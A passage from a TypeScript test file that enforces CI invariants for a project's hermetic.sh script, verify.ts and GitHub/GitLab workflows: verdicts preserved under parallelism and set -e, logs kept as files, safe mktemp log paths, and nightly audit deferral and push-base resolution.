		const K = `DIFFUSION_JOBS${'_TABLE'}`;
		const controls = [
			`: "\${${K}:=dedalo_bad}"`,
			`process.env.${K} = 'dedalo_bad'`,
			`${K}=dedalo_bad`,
			`${K}: readEnv('${K}') ?? 'dedalo_bad'`,
		];
		for (const control of controls) {
			const hits = extract(control);
			expect(hits.length, `shape control not matched, the scan is blind to it: ${control}`).toBe(1);
			expect(guardRe.test((hits[0] as { value: string }).value)).toBe(false);
		}
		// Negative control: an expression RHS is not a literal — the unquoted
		// grammar this replaces read `= process.env.X` as a literal 'process'.
		expect(
			extract(`const PRELOAD = process.env.${K};`),
			'the scan captured a phantom literal out of an expression assignment — the quoted-literal grammar regressed',
		).toHaveLength(0);

		// EXEMPT, with its reason: the seam gate's own negative controls are
		// deliberately invalid literals — they exist to prove the engine's
		// load-time refusal fires. The exemption is kept LIVE below: if that file
		// stops containing a non-conforming literal, the row is stale and red.
		const EXEMPT = 'test/unit/diffusion_jobs_table_seam.test.ts';

		const glob = new Glob('**/*.{ts,sh}');
		const offenders: string[] = [];
		let sites = 0;
		let exemptBadLiterals = 0;
		for (const dir of ['scripts', 'test']) {
			for (const rel of glob.scanSync({ cwd: join(repoRoot, dir) })) {
				const file = join(dir, rel).replaceAll('\\', '/');
				for (const { key, value } of extract(read(file))) {
					sites++;
					if (guardRe.test(value)) continue;
					if (file === EXEMPT) {
						exemptBadLiterals++;
						continue;
					}
					offenders.push(`${file}: ${key} = '${value}'`);
				}
			}
		}
		expect(
			offenders,
			`A diffusion table-override literal violates the engine's seam guard ${guardRe} (src/diffusion/jobs/schema.ts / diffusion_delete.ts). The guard THROWS AT MODULE LOAD, so the first gate whose closure imports either module dies at import with this value in the env — the db_tier.sh latent kill of 2026-08-25. Rename the table, never the regex; the prefix is what stops production being redirected to an arbitrary table:`,
		).toEqual([]);
		// Anti-vacuity floor: 12 assignment sites measured 2026-08-25 (db_tier.sh
		// 2, test/preload/session_db.ts 2, scripts/update_drill.ts 2,
		// scripts/client_test_server.ts 2, the seam gate's 2 negative controls,
		// the 2 SCRATCH_ACTIVITY_TABLE consts). Under 8 means the shapes or the
		// walk broke, not that the repo cleaned itself up.
		expect(
			sites,
			`only ${sites} diffusion table-override assignment sites found under scripts/ and test/ — the scan shapes or the directory walk are broken and this rule is passing over nothing`,
		).toBeGreaterThanOrEqual(8);
		expect(
			exemptBadLiterals,
			`${EXEMPT} is exempted as the home of the deliberate BAD literals that prove the engine refusal, but it no longer contains any — the exemption is stale; delete it`,
		).toBeGreaterThan(0);
	});

	/**
	 * RULE 15 — CONCURRENCY MAY NEVER COST A VERDICT.
	 *
	 * Phase 4 of the parallel-test work made three whole-tree stages run at the
	 * same time: typecheck ∥ lint in BOTH `scripts/ci/hermetic.sh` and
	 * `scripts/verify.ts`, and the isolated daemon packages (DAEMON_PACKAGES,
	 * derived — site_builder, server_api/v2, host_agent) concurrently in
	 * hermetic.sh. Every one of those is safe ONLY while both branches are still
	 * waited on and both verdicts still reported. The failure mode is silent and
	 * it is the reason this rule exists rather than a comment: under `set -e` a
	 * first failing background job that is not explicitly waited on aborts the
	 * script, and the SECOND package's result — pass or fail — is never printed.
	 * The tier stays "red", so nobody notices that half its coverage stopped
	 * being reported at all.
	 *
	 * MEASURED, both directions, on Bun 1.4.0: `bun run --parallel a b` exits 1
	 * when a script fails WITH AND WITHOUT `--no-exit-on-error`. The flag does not
	 * swallow the failure; it only lets the other script finish first. So the flag
	 * is required here (a red lint must not pre-empt the typecheck's verdict), and
	 * dropping it is a real regression in what the tier reports.
	 */
	test('parallelised CI stages still wait on and report every verdict (rule 15)', () => {
		const hermeticRaw = readFileSync(join(repoRoot, 'scripts/ci/hermetic.sh'), 'utf8');
		// COMMENTS ARE NOT CODE, and this file's comments DISCUSS the very command
		// the matcher looks for ("`bun run --parallel` runs SCRIPTS, not arbitrary
		// commands"). Scanning raw text flagged the prose explaining the rule —
		// the same shape mock_isolation_tripwire records: a raw read baselines a
		// file for MENTIONING the thing the rule bans. Strip shell comment lines
		// for the CODE assertions; the toContain checks below still read the raw
		// text, since they are looking for a line that must literally be present.
		const hermetic = hermeticRaw
			.split('\n')
			.filter((line) => !line.trimStart().startsWith('#'))
			.join('\n');
		const verify = readFileSync(join(repoRoot, 'scripts/verify.ts'), 'utf8');

		// Positive controls FIRST: a matcher that cannot catch the planted
		// offender proves nothing about a clean scan.
		// Anchored to the START of a line: an INVOCATION, never a mention. The
		// unanchored form flagged this file's own `echo "== hermetic: typecheck +
		// lint (bun run --parallel)"` label and its explanatory comments — a
		// matcher that cannot tell a command from prose about the command reports
		// the rule's own documentation as the violation.
		const parallelWithoutFlag = (text: string): boolean =>
			/^[ \t]*bun run --parallel(?! --no-exit-on-error)/m.test(text);
		expect(
			parallelWithoutFlag('bun run --parallel typecheck lint'),
			'matcher control: a --parallel call missing --no-exit-on-error must be flagged, or this rule is vacuous',
		).toBe(true);
		expect(parallelWithoutFlag('bun run --parallel --no-exit-on-error typecheck lint')).toBe(false);
		// ...and a MENTION in prose or an echo label is not an invocation.
		expect(parallelWithoutFlag('# see `bun run --parallel` for the script runner')).toBe(false);
		expect(parallelWithoutFlag('echo "== typecheck + lint (bun run --parallel)"')).toBe(false);

		// hermetic.sh: the concurrent typecheck+lint keeps the flag that makes
		// both verdicts survive.
		expect(hermeticRaw).toContain(
			'bun run --parallel --no-exit-on-error typecheck lint lint:browser',
		);
		expect(
			parallelWithoutFlag(hermetic),
			"scripts/ci/hermetic.sh runs `bun run --parallel` without --no-exit-on-error: one red stage will pre-empt the other stage's verdict",
		).toBe(false);

		// Both scripts it names must be real package.json scripts — `bun run
		// --parallel` runs SCRIPTS, so a renamed script turns the stage into a
		// "script not found" that `set -e` converts into an unexplained tier failure.
		const pkg = JSON.parse(readFileSync(join(repoRoot, 'package.json'), 'utf8')) as {
			scripts: Record<string, string>;
		};
		for (const name of ['typecheck', 'lint', 'lint:browser']) {
			expect(
				pkg.scripts[name],
				`package.json must define the "${name}" script that hermetic.sh runs in parallel`,
			).toBeString();
		}

		// hermetic.sh: EVERY daemon package is backgrounded, waited on by pid with
		// its status captured, and named in its own RED verdict. The set is the
		// DERIVED one (DAEMON_PACKAGES), never a count typed here. Anchored at line
		// start: a comment MENTIONING the call is not a job.
		const backgroundedIn = (text: string): string[] =>
			[...text.matchAll(/^daemon_gate (\S+) > \S+ 2>&1 &$/gm)].map((m) => m[1] as string);
		expect(
			backgroundedIn('# daemon_gate x > /tmp/y 2>&1 &\ndaemon_gate a/b > /tmp/z.$$ 2>&1 &\n'),
			'matcher control: a commented call is prose, an unindented call is a job',
		).toEqual(['a/b']);
		expect(
			backgroundedIn(hermeticRaw).sort(),
			'hermetic.sh must background exactly the derived daemon packages (every locked package with its own bunfig.toml) — a missing one runs nowhere, an extra one is not a package',
		).toEqual([...DAEMON_PACKAGES].sort());
		// Each job's log is a mktemp'd variable, never a predictable path: a literal
		// `/tmp/x.$$` redirect follows a pre-planted symlink and can be pre-created
		// world-readable (the agent suite prints test bearer/pairing material).
		const unsafeLogsIn = (text: string): string[] =>
			[...text.matchAll(/^daemon_gate \S+ > (\S+) 2>&1 &$/gm)]
				.map((m) => m[1] as string)
				.filter((target) => {
					const v = /^"\$(\w+)"$/.exec(target)?.[1];
					if (v === undefined) return true;
					return !new RegExp(
						`^${v}="\\$\\(mktemp "\\$\\{TMPDIR:-/tmp\\}/[\\w.]+\\.XXXXXX"\\)"$`,
						'm',
					).test(text);
				});
		expect(
			unsafeLogsIn(
				'daemon_gate a > /tmp/z.$$ 2>&1 &\nx_log="$(mktemp "${TMPDIR:-/tmp}/d.XXXXXX")"\ndaemon_gate b > "$x_log" 2>&1 &\ndaemon_gate c > "$y_log" 2>&1 &\n',
			),
			'matcher control: a literal path and an unassigned var are unsafe, a mktemp var is not',
		).toEqual(['/tmp/z.$$', '"$y_log"']);
		expect(
			unsafeLogsIn(hermeticRaw),
			'hermetic.sh daemon job logs must be mktemp-created variables (symlink/pre-create safe), like daemon_gate() own log',
		).toEqual([]);
		const waits = hermeticRaw.match(/wait "\$\w+" \|\| \w+=\$\?/g) ?? [];
		expect(
			waits.length,
			"every backgrounded daemon gate must be waited on with its exit status captured, or `set -e` drops the other package's verdict",
		).toBe(DAEMON_PACKAGES.length);
		for (const pkg of DAEMON_PACKAGES) {
			expect(
				hermeticRaw.includes(`== hermetic: RED in ${pkg} (exit `),
				`hermetic.sh never names ${pkg} in a RED verdict — its exit status is captured and then consulted by nobody`,
			).toBe(true);
		}

		// verify.ts: the concurrent static stages have a PINNED report order, so
		// the summary table cannot reshuffle between runs.
		// The browser-lint budget (P1-17) joined the concurrent static block: `biome
		// check .` cannot see the trees biome.jsonc excludes, so a green lint says
		// nothing about them and the budget is a SEPARATE verdict that must survive
		// alongside the other two.
		// DERIVED, not spelled: the functions the concurrent block awaits are read
		// off the `Promise.all([...])` call, each resolved to the stage NAME its body
		// pushes, and every one of those names must sit in STATIC_STAGE_ORDER (and
		// nothing else may — a name in the order that no concurrent stage reports
		// is a stale row). A pin on the literal line let a fourth stage be added
		// only by rewriting the gate; the rule is about the pairing.
		const concurrent = verify.match(/await Promise\.all\(\[([^\]]+)\]\);/)?.[1];
		expect(
			concurrent,
			'verify.ts no longer runs its static stages under Promise.all',
		).toBeDefined();
		const awaited = [...(concurrent as string).matchAll(/(\w+)\(\)/g)].map((m) => m[1] as string);
		expect(awaited.length, 'the concurrent static block lost its stages').toBeGreaterThanOrEqual(3);
		const stageNameOf = (fn: string): string => {
			const body = verify.match(new RegExp(`async function ${fn}\\(\\)[\\s\\S]*?\\n}`))?.[0] ?? '';
			const names = [...body.matchAll(/results\.push\(\{\s*name:\s*'([A-Za-z0-9_:]+)'/g)].map(
				(m) => m[1] as string,
			);
			expect(new Set(names).size, `${fn}() must report exactly one stage name`).toBe(1);
			return names[0] as string;
		};
		const reported = awaited.map(stageNameOf);
		const order = verify.match(/const STATIC_STAGE_ORDER = \[([^\]]+)\];/)?.[1];
		expect(
			order,
			'verify.ts runs its static stages concurrently, so it must pin their summary order — a verdict table that reshuffles is one people stop reading',
		).toBeDefined();
		const pinned = [...(order as string).matchAll(/'([^']+)'/g)].map((m) => m[1] as string);
		expect(
			[...reported].sort(),
			'every concurrently-run static stage must appear in STATIC_STAGE_ORDER, and nothing else may, or the summary reshuffles',
		).toEqual([...pinned].sort());
		expect(reported).toContain('lint:browser');
	});

	/**
	 * Rule 15b — A DAEMON LOG IS KEPT AS A FILE BEFORE IT IS PRINTED (2026-10-25). The
	 * container's stdout can turn non-blocking (EAGAIN: "cat: write error: Resource
	 * temporarily unavailable"); the retry kept the verdicts but the printed copy was the
	 * only one, so the log was lost. hermetic.sh's REAL `dump_log` is run here, under
	 * `set -euo pipefail` as in the tier, with stdout CLOSED: it must keep the file
	 * byte-for-byte in HERMETIC_LOG_DIR, succeed (printing is never a verdict), and remove
	 * its temp log. With stdout open it prints a BOUNDED tail. Every daemon package's
	 * log must go through it.
	 */
	test('daemon logs are kept as files first, then a bounded tail is printed best-effort (rule 15b)', () => {
		const hermeticRaw = readFileSync(join(repoRoot, 'scripts/ci/hermetic.sh'), 'utf8');
		const fn = /^dump_log\(\) \{\n[\s\S]*?\n\}$/m.exec(hermeticRaw)?.[0];
		expect(
			fn,
			'hermetic.sh no longer defines dump_log() — the rule has nothing to run',
		).toBeDefined();
		const tail = /^HERMETIC_LOG_TAIL=(\d+)$/m.exec(hermeticRaw)?.[1];
		expect(tail, 'hermetic.sh must bound the printed tail (HERMETIC_LOG_TAIL=<n>)').toBeDefined();
		expect(hermeticRaw).toMatch(
			/^HERMETIC_LOG_DIR="\$\{DEDALO_CI_LOG_DIR:-\$REPO_ROOT\/ci-logs\}\/hermetic"$/m,
		);
		// Every backgrounded package is dumped through it — none printed by a bare cat.
		for (const pkg of DAEMON_PACKAGES)
			expect(hermeticRaw, `${pkg}'s log is not dumped through dump_log`).toMatch(
				new RegExp(`^dump_log "\\$\\w+" ${pkg.replace(/[/.]/g, '\\$&')}$`, 'm'),
			);
		// …and the upload sides keep that directory WHATEVER the tier said — a red run is
		// the one case the kept file exists for. Planted controls first.
		const tierStep = '      - name: t\n        run: bash scripts/ci/hermetic.sh\n';
		const upload = (cond: string | null, path = 'ci-logs/hermetic', pin = 'a'.repeat(40)) =>
			`      - name: keep\n${cond === null ? '' : `        if: ${cond}\n`}        uses: actions/upload-artifact@${pin} # v7\n        with:\n          path: ${path}\n`;
		const gh = (steps: string) =>
			`jobs:\n  hermetic:\n    runs-on: x\n    steps:\n${steps}  other:\n    steps:\n${upload('always()')}`;
		expect(githubLogUploadFaults(gh(tierStep + upload('always()')))).toEqual([]);
		for (const [label, yml] of [
			['condition removed (default success())', gh(tierStep + upload(null))],
			['if: success()', gh(tierStep + upload('success()'))],
			['upload BEFORE the tier', gh(upload('always()') + tierStep)],
			['another path', gh(tierStep + upload('always()', 'ci-logs'))],
			['unpinned action', gh(tierStep + upload('always()', 'ci-logs/hermetic', 'v7'))],
			['only another job uploads', gh(tierStep)],
		] as const)
			expect(githubLogUploadFaults(yml).length, `planted: ${label}`).toBeGreaterThan(0);
		const gl = (artifacts: string, exportLine = true) =>
			`hermetic:\n  before_script:\n${exportLine ? '    - export DEDALO_CI_LOG_DIR="$CI_PROJECT_DIR/ci-logs"\n' : ''}    - cd /tmp/x\n  script:\n    - bash scripts/ci/hermetic.sh\n${artifacts}other:\n  artifacts:\n    when: always\n    paths:\n      - ci-logs/hermetic/\n`;
		const art = (when: string | null, path = 'ci-logs/hermetic/') =>
			`  artifacts:\n${when === null ? '' : `    when: ${when}\n`}    paths:\n      - ${path}\n`;
		expect(gitlabLogArtifactFaults(gl(art('always')))).toEqual([]);
		for (const [label, yml] of [
			['when: on_success', gl(art('on_success'))],
			['when removed (default on_success)', gl(art(null))],
			['another path', gl(art('always', 'ci-logs/'))],
			['no artifacts on the job', gl('')],
			['the log dir not pointed into the clone', gl(art('always'), false)],
		] as const)
			expect(gitlabLogArtifactFaults(yml).length, `planted: ${label}`).toBeGreaterThan(0);
		expect(
			githubLogUploadFaults(readFileSync(join(repoRoot, '.github/workflows/ci.yml'), 'utf8')),
			'ci.yml: the hermetic job must keep its logs on a red run',
		).toEqual([]);
		expect(
			gitlabLogArtifactFaults(readFileSync(join(repoRoot, '.gitlab-ci.yml'), 'utf8')),
			'.gitlab-ci.yml: the hermetic job must keep its logs on a red run',
		).toEqual([]);

		const lines = Number(tail) + 50;
		const dir = mkdtempSync(join(tmpdir(), 'dedalo-dump-log-'));
		try {
			const run = (closeStdout: boolean) => {
				const log = join(dir, `daemon.${closeStdout ? 'closed' : 'open'}.log`);
				const body = `${Array.from({ length: lines }, (_, i) => `line ${i + 1}`).join('\n')}\n`;
				writeFileSync(log, body);
				const logDir = join(dir, closeStdout ? 'kept-closed' : 'kept-open');
				const script = [
					'set -euo pipefail',
					closeStdout ? 'exec 1>&-' : '',
					`HERMETIC_LOG_DIR=${JSON.stringify(logDir)}`,
					`HERMETIC_LOG_TAIL=${tail}`,
					fn as string,
					`dump_log ${JSON.stringify(log)} publication/site_builder`,
					'echo "after dump_log" >&2',
				].join('\n');
				const proc = Bun.spawnSync(['bash', '-c', script], { stdout: 'pipe', stderr: 'pipe' });
				return {
					body,
					log,
					kept: join(logDir, 'publication_site_builder.log'),
					code: proc.exitCode,
					out: proc.stdout.toString(),
					err: proc.stderr.toString(),
				};
			};
			const closed = run(true);
			expect(closed.code, `dump_log failed with stdout closed:\n${closed.err}`).toBe(0);
			expect(closed.err).toContain('after dump_log');
			expect(existsSync(closed.kept), 'the log was not kept as a file').toBe(true);
			expect(readFileSync(closed.kept, 'utf8')).toBe(closed.body);
			expect(existsSync(closed.log), 'the temp log was not removed').toBe(false);

			const open = run(false);
			expect(open.code, open.err).toBe(0);
			expect(readFileSync(open.kept, 'utf8')).toBe(open.body);
			expect(open.out).toContain(`full log (${lines} lines): ${open.kept}`);
			expect(open.out).toContain(`line ${lines}\n`);
			// Bounded: the first lines past the tail are not printed.
			expect(open.out).not.toContain('line 1\n');
			expect(open.out).not.toContain(`line ${lines - Number(tail)}\n`);
			expect(open.out).toContain(`line ${lines - Number(tail) + 1}\n`);
		} finally {
			rmSync(dir, { recursive: true, force: true });
		}
	});

	/**
	 * Rule 16 — NO STAGE MAY ABORT THE TIER. Every stage command in
	 * `scripts/ci/hermetic.sh` records its own verdict; none runs bare under
	 * `set -e`.
	 *
	 * WHY THIS IS A SEPARATE RULE FROM 15 (2026-09-21). Rule 15 pins a SPELLING —
	 * that `bun run --parallel` carries `--no-exit-on-error` — and the script's
	 * header narrates the hazard twice more in prose ("a red lint silently
	 * disarmed all 101 invariant gates"). Both were satisfied while the
	 * dependency-audit stage sat there as a bare `bun run scripts/ci/audit.ts`:
	 * under `set -e` a red ratchet exited the tier at that line, and the two
	 * daemon-package gates below it — the ONLY mechanical run
	 * publication/site_builder and publication/server_api/v2 ever get, install +
	 * tsc + suite + coverageThreshold — executed nothing at all. Measured on
	 * master 625249c9 and on the run before it: 15 unaccepted advisories, zero
	 * daemon output in either log, tier red for a reason that named neither
	 * package.
	 *
	 * A rule that pins one stage's flag cannot see the stage that has no flag. So
	 * this one measures the OUTCOME over every stage: an invocation that can fail
	 * must either capture its status (`|| rc=$?`, consulted afterwards) or be an
	 * ENUMERATED exemption with a written reason.
	 */
	test('no hermetic.sh stage aborts the tier — every stage records its verdict (rule 16)', () => {
		const raw = readFileSync(join(repoRoot, 'scripts/ci/hermetic.sh'), 'utf8');

		// The ONE stage that may abort, and why: nothing downstream can run
		// without its dependencies, and it fails before any verdict exists to
		// report. Shrink-only — an entry added here needs its reason.
		const MAY_ABORT: ReadonlyArray<{ fragment: string; reason: string }> = [
			{
				fragment: 'bun install --frozen-lockfile',
				reason:
					'the tier has nothing to run without its dependencies; a failed install is reported by the step itself, and continuing would only produce cascading module-resolution noise',
			},
		];

		/**
		 * Top-level `bun …` invocations: comments stripped, and function bodies
		 * skipped (daemon_gate() runs its own `bun install`/`bun test` inside a
		 * subshell whose status the caller already captures by pid — rule 15).
		 *
		 * A stage is GUARDED in either of the two shapes the script actually uses:
		 * `… || rc=$?` on the line itself, or `… || {` opening a block that
		 * assigns `$?` before it closes. The one-line form alone was not enough —
		 * the typecheck∥lint stage uses the block form, and a matcher that knows
		 * only one spelling would report the tier's best-documented stage as the
		 * offender while still missing a genuinely bare one.
		 */
		const topLevelBunLines = (text: string): { line: string; guarded: boolean }[] => {
			const found: { line: string; guarded: boolean }[] = [];
			const lines = text.split('\n');
			let depth = 0;
			for (let i = 0; i < lines.length; i++) {
				const code = (lines[i] as string).replace(/\s+#.*$/, '');
				if (code.trimStart().startsWith('#')) continue;
				const atTopLevel = depth === 0;
				// Track function bodies by brace balance; good enough for a shell
				// script whose functions are all `name() {` … `}`.
				depth += (code.match(/\{/g) ?? []).length - (code.match(/\}/g) ?? []).length;
				if (depth < 0) depth = 0;
				if (!atTopLevel) continue;
				if (!/^[ \t]*bun (run|test) /.test(code)) continue;
				let guarded = /\|\|\s*\w+=\$\?/.test(code);
				if (!guarded && /\|\|\s*\{\s*$/.test(code)) {
					// Walk the `|| { … }` block and accept an assignment of $? in it.
					for (let j = i + 1; j < lines.length; j++) {
						const body = lines[j] as string;
						if (/^[ \t]*\}/.test(body)) break;
						if (/\w+=\$\?/.test(body)) {
							guarded = true;
							break;
						}
					}
				}
				found.push({ line: code.trim(), guarded });
			}
			return found;
		};
		const unguardedIn = (text: string): string[] =>
			topLevelBunLines(text)
				.filter((s) => !s.guarded)
				.map((s) => s.line);

		// Positive controls FIRST — a matcher that cannot catch the planted
		// offender proves nothing about a clean scan. The planted shape is the
		// exact one that shipped: a bare stage invocation at top level.
		const planted = 'echo "== stage"\nbun run scripts/ci/audit.ts\n';
		expect(
			unguardedIn(planted),
			'matcher control: a bare top-level `bun run` stage must be flagged, or this rule is vacuous',
		).toEqual(['bun run scripts/ci/audit.ts']);
		expect(unguardedIn('bun run scripts/ci/audit.ts || da_rc=$?')).toEqual([]);
		// The BLOCK form records the verdict just as well, and must not be flagged.
		expect(
			unguardedIn(
				'bun run --parallel --no-exit-on-error typecheck lint || {\n\ttier_status=$?\n}\n',
			),
			'the `|| { rc=$? … }` form records the verdict too — flagging it would make the rule unsatisfiable',
		).toEqual([]);
		// ...but a block that records NOTHING is still an abort.
		expect(
			unguardedIn('bun run x || {\n\techo "red"\n}\n'),
			'a `|| { … }` block that never captures $? leaves no verdict behind',
		).toEqual(['bun run x || {']);
		// ...and neither prose nor a body inside a function is an unguarded stage.
		expect(unguardedIn('# bun run scripts/ci/audit.ts explains the ratchet')).toEqual([]);
		expect(
			unguardedIn('daemon_gate() {\n\tbun test\n}\n'),
			'a `bun test` inside a function body is not a tier stage — its caller captures the status',
		).toEqual([]);

		const exempt = (line: string): boolean =>
			MAY_ABORT.some((entry) => line.includes(entry.fragment));
		for (const entry of MAY_ABORT) {
			expect(
				raw.includes(entry.fragment),
				`MAY_ABORT names \`${entry.fragment}\`, which scripts/ci/hermetic.sh no longer runs — a stale exemption is red, so the list cannot rot`,
			).toBe(true);
			expect(
				entry.reason.trim().length,
				`the MAY_ABORT entry for \`${entry.fragment}\` needs a written reason`,
			).toBeGreaterThan(40);
		}

		const stages = topLevelBunLines(raw).map((s) => s.line);
		// Anti-vacuity floor: the tier really does run several stages this way, so
		// a scan that suddenly sees none has stopped reading the script.
		expect(
			stages.length,
			'rule 16 found no top-level `bun` stage in hermetic.sh — the scan, not the script, is what changed',
		).toBeGreaterThanOrEqual(4);

		const unguarded = unguardedIn(raw).filter((line) => !exempt(line));
		expect(
			unguarded,
			'scripts/ci/hermetic.sh stage(s) run bare under `set -e`: a red one EXITS the tier and every stage below it — the daemon package gates included — reports nothing. Capture the status (`|| rc=$?`) and fold it into tier_status, or add a reasoned MAY_ABORT entry',
		).toEqual([]);

		// The captured statuses must actually be CONSULTED. A `|| rc=$?` whose
		// variable nobody reads is a verdict recorded and thrown away.
		//
		// COMMENTS ARE NOT CODE — the same trap rule 15 records, and this scan walked
		// straight into it: hermetic.sh's own comment explaining the pattern ("`||
		// rc=$?` keeps `set -e` from aborting") made the rule demand a `$rc` test for
		// a variable no line ever assigns. Strip comment lines first.
		const codeOnly = raw
			.split('\n')
			.filter((line) => !line.trimStart().startsWith('#'))
			.join('\n');
		const captured = [...codeOnly.matchAll(/\|\|\s*(\w+)=\$\?/g)].map((m) => m[1] as string);
		expect(
			new Set(captured).size,
			'rule 16 found no captured stage statuses — the scan has stopped reading the script',
		).toBeGreaterThanOrEqual(4);
		for (const name of new Set(captured)) {
			expect(
				new RegExp(`\\[ "\\$${name}" -(eq|ne) 0 \\]`).test(codeOnly),
				`hermetic.sh captures \`${name}\` but never tests it — a recorded verdict nobody reads is the same silence as no verdict`,
			).toBe(true);
		}
	});

	/**
	 * Rule 17 — THE TIME-BASED CHECKS HAVE A NIGHTLY HOME (2026-09-26).
	 *
	 * The push gate went red on pushes that changed nothing it measured: a new
	 * upstream advisory in `bun audit`, a vendored row's review window closing
	 * overnight. hermetic.sh now DEFERS those — the audit stage runs only when a push
	 * changes its inputs, and vendor_advisory_tripwire's calendar legs are dropped —
	 * and a deferral is only honest while something runs them unconditionally. That
	 * something is .github/workflows/nightly.yml; `nightlyFaults` is the judge, and
	 * the controls feed it the real files with one fault planted at a time.
	 */
	test('the time-based checks the push gate defers have a nightly home that can fail and report (rule 17)', () => {
		const hermetic = read('scripts/ci/hermetic.sh');
		const nightlyPath = join(repoRoot, '.github', 'workflows', 'nightly.yml');
		const nightly = existsSync(nightlyPath) ? readFileSync(nightlyPath, 'utf8') : null;

		// The real pair is clean — and the deferral is really there (anti-vacuity: if
		// hermetic.sh stopped deferring, the rule would pass by owing nothing).
		expect(nightlyFaults(nightly, hermetic)).toEqual([]);
		expect(hermetic).toMatch(/^bun run scripts\/ci\/audit\.ts --changed-since\b/m);
		expect(hermetic).toMatch(/^export DEDALO_VENDOR_DATED_CHECKS=0$/m);
		const real = nightly as string;

		// Controls — each planted fault must be seen.
		const plant = (
			from: string | RegExp,
			to: string,
			where: 'nightly' | 'hermetic' = 'nightly',
		) => {
			const source = where === 'nightly' ? real : hermetic;
			const mutated = source.replace(from, to);
			expect(mutated, `control did not apply: ${String(from)}`).not.toBe(source);
			return where === 'nightly' ? nightlyFaults(mutated, hermetic) : nightlyFaults(real, mutated);
		};
		expect(nightlyFaults(null, hermetic).join()).toContain('does not exist');
		expect(plant(/^ {2}schedule:\n(?: {4}.*\n)+/m, '').join()).toContain('schedule');
		expect(
			plant(/^ {2}workflow_dispatch:/m, '  pull_request:\n  workflow_dispatch:').join(),
		).toContain('`pull_request`');
		expect(
			plant(
				/^permissions:\n {2}contents: read/m,
				'permissions:\n  contents: read\n  issues: write',
			).join(),
		).toContain('TOP-LEVEL');
		expect(
			plant(
				'    permissions:\n      issues: write',
				'    permissions:\n      issues: write\n      contents: write',
			).join(),
		).toContain('only issues: write');
		expect(plant(/^ {4}if: always\(\)$/m, '').join()).toContain('always()');
		expect(
			plant(
				'      - name: Open, update or close the ci-nightly issue',
				'      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n      - name: Open, update or close the ci-nightly issue',
			).join(),
		).toContain('checks out');
		expect(plant(/(audit\.ts --force) --require-network/, '$1').join()).toContain(
			'--require-network',
		);
		expect(plant(/(audit\.ts) --force/, '$1').join()).toContain('--force');
		expect(plant(/run: exit "\$RC"/, 'run: echo "$RC"').join()).toContain('never carried');
		expect(
			plant(/^ {8}id: audit$/m, '        id: audit\n        continue-on-error: true').join(),
		).toContain('continue-on-error');
		// The hermetic side: deferral kept, key value changed → red.
		expect(
			plant(
				/^export DEDALO_VENDOR_DATED_CHECKS=0$/m,
				'export DEDALO_VENDOR_DATED_CHECKS=1',
				'hermetic',
			).join(),
		).toContain('other than 0');
		// ...and an undeferred hermetic.sh owes no nightly at all.
		const undeferred = hermetic
			.replace(/ --changed-since "\$AUDIT_REFERENCE"/, '')
			.replace(/^export DEDALO_VENDOR_DATED_CHECKS=0$/m, '');
		expect(nightlyFaults(null, undeferred)).toEqual([]);
	});

	/**
	 * Rule 18 — THE AUDIT'S SKIP BASE IS THE WHOLE PUSH, measured by running it.
	 *
	 * The function is extracted from hermetic.sh verbatim and executed by bash in a
	 * scratch repository, with only the CI environment a push event provides. What is
	 * asserted is the OUTCOME the skip depends on — does `git diff <base>` see a
	 * lockfile change made in a non-tip commit — not how the function is spelled.
	 */
	test('the dependency audit skips only on a base that covers every pushed commit (rule 18)', () => {
		const hermetic = read('scripts/ci/hermetic.sh');
		const fn = hermetic.match(/^audit_reference\(\) \{\n[\s\S]*?^\}$/m)?.[0];
		expect(fn, 'hermetic.sh defines no audit_reference() function').toBeDefined();
		expect(hermetic).toMatch(/^AUDIT_REFERENCE="\$\(audit_reference\)" \|\| AUDIT_REFERENCE=""$/m);
		expect(hermetic).toMatch(
			/^bun run scripts\/ci\/audit\.ts --changed-since "\$AUDIT_REFERENCE"( |$)/m,
		);

		const scratch = mkdtempSync(join(tmpdir(), 'dedalo-audit-base-'));
		try {
			const git = (...args: string[]) => {
				const r = Bun.spawnSync(['git', '-C', scratch, ...args], {
					stdout: 'pipe',
					stderr: 'pipe',
				});
				expect(r.exitCode, `git ${args.join(' ')}: ${r.stderr.toString()}`).toBe(0);
				return r.stdout.toString().trim();
			};
			const commit = (file: string, body: string, message: string) => {
				writeFileSync(join(scratch, file), body);
				git('add', file);
				git('-c', 'user.name=t', '-c', 'user.email=t@t', 'commit', '--quiet', '-m', message);
				return git('rev-parse', 'HEAD');
			};
			git('init', '--quiet', '-b', 'master');
			const before = commit('README', 'a\n', 'on the remote');
			commit('bun.lock', 'bumped\n', 'push 1/3: the lockfile bump');
			commit('src.ts', 'x\n', 'push 2/3');
			const tip = commit('src.ts', 'y\n', 'push 3/3');
			expect(tip).not.toBe(before);

			const resolve = (env: Record<string, string>) => {
				// Only what this leg's event hands the tier: the CI variables of the run
				// executing THIS gate (a real push on GitHub) are unset first.
				const exports = Object.entries(env)
					.map(([k, v]) => `export ${k}='${v}'\n`)
					.join('');
				const script =
					'set -euo pipefail\n' +
					'unset GITHUB_BASE_REF CI_MERGE_REQUEST_TARGET_BRANCH_NAME DEDALO_CI_AUDIT_BASE ' +
					'GITHUB_EVENT_NAME GITHUB_EVENT_PATH CI_COMMIT_BEFORE_SHA\n' +
					`${exports}CI_REFERENCE=""\n${fn}\naudit_reference || true\n`;
				const r = Bun.spawnSync(['bash', '-c', script], {
					cwd: scratch,
					stdout: 'pipe',
					stderr: 'pipe',
				});
				return r.stdout.toString().trim();
			};
			const event = (payload: unknown) => {
				const path = join(scratch, `.event-${Math.random().toString(36).slice(2)}.json`);
				writeFileSync(path, JSON.stringify(payload));
				return { GITHUB_EVENT_NAME: 'push', GITHUB_EVENT_PATH: path };
			};
			const diffSees = (base: string) =>
				git('diff', '--name-only', base, '--').split('\n').includes('bun.lock');

			// GitHub push: the payload's `before` — and the diff from it sees the bump.
			const github = resolve(event({ before }));
			expect(github).toBe(before);
			expect(diffSees(github)).toBe(true);
			// The defect this replaced, as a control: HEAD^ hides the bump.
			expect(diffSees(git('rev-parse', 'HEAD^'))).toBe(false);
			// GitLab push and an explicit base (pre-push hook / ci:local) likewise.
			expect(resolve({ CI_COMMIT_BEFORE_SHA: before })).toBe(before);
			expect(resolve({ DEDALO_CI_AUDIT_BASE: before })).toBe(before);
			// Fail-safe: everything unconfident resolves to NOTHING — audit.ts runs.
			expect(resolve(event({ before: '0'.repeat(40) }))).toBe(''); // a new branch
			expect(resolve(event({}))).toBe(''); // no `before` in the payload
